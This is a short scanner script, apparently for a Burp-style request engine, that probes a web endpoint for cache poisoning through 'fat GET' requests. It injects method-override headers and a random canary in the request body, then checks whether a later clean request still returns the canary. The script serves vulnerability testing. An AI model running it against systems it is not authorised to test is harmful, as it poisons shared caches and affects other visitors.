// Param Miner fat GET: target.req is a GET with a Content-Length header and two %s, a cache-buster value in the query then the end of a body parameter (GET /?q=1&cb=%s ... q=1%s). Poisons with a canary in the body; keeps the poison and a later canary-free request that still shows it.
fn queue_requests(target, wordlists) {
    if target.req.starts_with("P") { throw "cache-fat-get: target.req must be a GET"; }
    if !target.req.contains("Content-Length: ") { throw "cache-fat-get: target.req needs a Content-Length header"; }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, requests_per_connection: 100 });
    let head_len = target.req.index_of("\r\n\r\n");
    let template = target.req.sub_string(0, head_len) + "\r\nX-HTTP-Method-Override: POST\r\nX-HTTP-Method: POST\r\nX-Method-Override: POST" + target.req.sub_string(head_len);
    engine.set_state("canary", randstr(10, false));
    engine.set_state("buster", randstr(10));
    engine.queue(template, [engine.state("buster"), engine.state("canary")], #{ label: "poison" });
}
fn handle_response(req, interesting) {
    let engine = req.engine;
    let canary = engine.state("canary");
    let buster = engine.state("buster");
    let poisoned = req.response.contains(canary);
    if req.label == "poison" {
        if !poisoned {
            print("cache-fat-get: the body value is not reflected");
            return;
        }
        engine.set_state("first", req);
        for i in 0..5 { engine.queue(req.template, [buster, canary], #{ label: "repeat" }); }
        engine.queue(req.template, [buster, ""], #{ label: "clean" });
    } else if req.label == "clean" && poisoned {
        req.label = "Web Cache Poisoning via Fat GET";
        table.add(engine.state("first"));
        table.add(req);
    }
}
